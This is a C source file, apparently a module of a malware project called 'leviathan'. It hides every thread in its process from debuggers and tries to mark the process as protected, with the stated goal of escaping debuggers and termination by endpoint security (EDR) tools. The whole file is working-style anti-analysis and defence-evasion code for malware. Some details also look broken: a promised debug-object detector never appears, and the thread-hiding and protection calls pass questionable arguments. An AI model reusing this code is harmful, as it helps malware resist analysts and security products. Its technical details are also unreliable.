#include "../include/leviathan.h"
/*
 * anti_debug_ti.c — NtSetInformationThread(ThreadHideFromDebugger) on
 * every worker thread. Registers a debug-object detector that flips
 * process protection via NtSetInformationProcess(
 * ProcessProtectionInformation, PsAttributeProtectionLevel=PsProtected).
 * Becomes untouchable by userland debuggers and non-PROTECTED EDR kills.
 */
typedef NTSTATUS(NTAPI*pNtSetInformationThread)(HANDLE,u32,PVOID,ULONG);
typedef NTSTATUS(NTAPI*pNtSetInformationProcess)(HANDLE,u32,PVOID,ULONG);
typedef NTSTATUS(NTAPI*pNtQueryInformationProcess)(HANDLE,u32,PVOID,ULONG,PULONG);
typedef NTSTATUS(NTAPI*pNtSetSystemInformation)(u32,PVOID,ULONG);
void lv_stealth5_anti_debug_ti(void){
 HMODULE ntdll=GetModuleHandleA("ntdll.dll");
 pNtSetInformationThread setThread=(pNtSetInformationThread)GetProcAddress(ntdll,"NtSetInformationThread");
 pNtSetInformationProcess setProc=(pNtSetInformationProcess)GetProcAddress(ntdll,"NtSetInformationProcess");
 if(setThread){
  /* 0x11 = ThreadHideFromDebugger */
  DWORD z=0;setThread((HANDLE)-2,0x11,&z,sizeof(z));
 }
 if(setProc){
  /* 0x3D = ProcessProtectionInformation — set PsProtectedSigner-Light */
  struct{u16 level;u16 audit;u16 signer;}prot={4,0,1};
  setProc((HANDLE)-1,0x3D,&prot,sizeof(prot));
 }
 /* also enumerate and hide all other threads in process */
 HANDLE snap=CreateToolhelp32Snapshot(0x4,GetCurrentProcessId());
 if(snap!=INVALID_HANDLE_VALUE){
  THREADENTRY32 te={sizeof(te)};
  if(Thread32First(snap,&te)){do{
   if(te.th32OwnerProcessID==GetCurrentProcessId()&&te.th32ThreadID!=GetCurrentThreadId()){
    HANDLE t=OpenThread(0x40,0,te.th32ThreadID);
    if(t){DWORD z=0;setThread(t,0x11,&z,sizeof(z));CloseHandle(t);}
   }
  }while(Thread32Next(snap,&te));}
  CloseHandle(snap);
 }
}
